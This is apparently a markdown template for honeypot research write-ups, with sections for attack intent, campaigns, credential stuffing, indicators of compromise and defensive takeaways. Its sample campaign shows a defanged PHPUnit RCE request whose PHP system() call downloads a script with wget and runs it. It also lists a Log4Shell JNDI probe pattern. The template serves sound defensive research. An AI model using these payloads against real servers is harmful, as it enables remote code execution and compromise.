# Findings: <sensor-id>, <YYYY-MM-DD> → <YYYY-MM-DD>

> Copy this file to `findings/YYYY-MM-<short-title>.md` for each write-up.
> Rules: **defang every IOC** (`hxxp://`, `[.]`), reference malware by **hash only**,
> publish aggregates rather than raw logs, and never interact with attacker infrastructure.
> See [SECURITY.md](SECURITY.md).

## 1. Summary (TL;DR)

<!-- 3–5 sentences a busy reader can act on. Example:
Over 14 days a single VPS in Frankfurt received 41,203 requests from 3,118 IPs.
63% hunted for leaked secrets (.env, .git/config). The most active campaign
(2,410 requests, 212 IPs, mostly AS14061) chained a PHPUnit RCE probe with a
Mozi-style dropper. First Log4Shell probe arrived 6 h 12 min after the IP went live. -->

## 2. Collection setup

| Item | Value |
|---|---|
| Sensor ID / location | `vps-xxx-01`, <provider>, <region> |
| Deployment | Docker / native systemd, honeylure vX.Y.Z (commit `abc1234`) |
| Exposed | TCP/80 (HTTP), no TLS, no DNS name / DNS name `…` |
| Observation window | `YYYY-MM-DDTHH:MMZ` → `YYYY-MM-DDTHH:MMZ` (N days) |
| Time to first hit | `HH:MM` after the port opened |
| Enrichment | MaxMind GeoLite2 (`YYYY-MM-DD` build) / ip-api.com |
| Data handling | Passwords logged: yes/hashed · Retention: N days |

## 3. Volume & sources

| Metric | Value |
|---|---|
| Total events | |
| Unique source IPs | |
| Countries / ASNs | |
| Login attempts | |
| Malformed / TLS-on-HTTP | |

**Top ASNs:** (table: ASN · organisation · events · unique IPs · share)

**Timeline observations:** bursts, daily cycles, the delay before mass scanners (Censys/Shodan) appeared, and so on. Include the report's timeline chart screenshot.

## 4. What attackers wanted (intent breakdown)

| Tag | Events | % | Notes |
|---|---|---|---|
| secret_hunting | | | `.env`, `.git/config`, backups |
| admin_probe | | | |
| cms_probe | | | |
| iot_exploit | | | |
| log4shell | | | |
| … | | | |

## 5. Notable campaigns

### 5.x <Campaign name, e.g. "PHPUnit eval-stdin sweep">

- **First / last seen:** …
- **Sources:** N IPs, mainly ASxxxx (<org>), countries …
- **Fingerprint:** User-Agent `…`, header order or odd headers, request cadence
- **Request(s)** (defanged, trimmed):
  ```http
  POST /vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php HTTP/1.1
  User-Agent: …
  <?php system('cd /tmp; wget hxxp://198.51.100[.]7/x.sh; sh x.sh'); ?>
  ```
- **Targeted vulnerability:** CVE-XXXX-YYYY (<product>), with a link to the advisory
- **Payload analysis:** what the second stage *would* do, from static reading or public sandbox reports only. Hash: `sha256:…`
- **MITRE ATT&CK:** T1190 Exploit Public-Facing Application · T1105 Ingress Tool Transfer · …
- **Assessment:** botnet family / likely tooling, confidence (low/med/high) and why

## 6. Credential stuffing

| Rank | Username | Password | Count |
|---|---|---|---|
| 1 | | | |

Observations: default vendor credentials, CMS-specific usernames, and any overlap with known leaked lists.

## 7. Scanner & tooling fingerprints

| User-Agent / signature | Events | Assessment |
|---|---|---|
| `Mozilla/5.0 zgrab/0.x` | | Mass internet scanner (ZGrab) |
| `${jndi:ldap://…}` in headers | | Log4Shell spray |

## 8. Indicators of compromise (defanged)

| Type | Indicator | First seen | Context |
|---|---|---|---|
| ip | `198.51.100[.]7` | | dropper host referenced in payload |
| url | `hxxp://198.51.100[.]7/x.sh` | | stage-2 URL (**not fetched**) |
| sha256 | `…` | | from public sandbox report |

Also export them as CSV or STIX if you share with a community (MISP, AbuseIPDB, abuse.ch).

## 9. Defensive takeaways

<!-- Turn observations into advice: "Block web access to dotfiles at the proxy (`location ~ /\. { deny all; }`)",
"Remove vendor/ from web roots", "Rate-limit /wp-login.php", "Patch CVE-…", detection rules (Sigma/Suricata) you derived. -->

## 10. Limitations

- Single sensor, single IP and provider: results reflect that address space's reputation.
- Low-interaction: multi-stage attacks stop at the first request we can't serve realistically.
- Geo/ASN data is approximate. Source IPs are often compromised hosts, proxies or VPNs, not the operator.
- Tagging is regex-based. Spot-check the tags before quoting the numbers.

## Appendix: queries used

```sql
-- events per tag
SELECT tag, COUNT(*) FROM event_tags GROUP BY tag ORDER BY 2 DESC;
-- campaign view: same target from many IPs
SELECT target, COUNT(*) n, COUNT(DISTINCT src_ip) ips, MIN(ts), MAX(ts)
FROM events GROUP BY target HAVING ips > 5 ORDER BY n DESC LIMIT 25;
-- top ASNs
SELECT i.asn, i.as_org, COUNT(*) n, COUNT(DISTINCT e.src_ip) ips
FROM events e JOIN ip_info i ON i.ip = e.src_ip GROUP BY i.asn ORDER BY n DESC LIMIT 15;
```
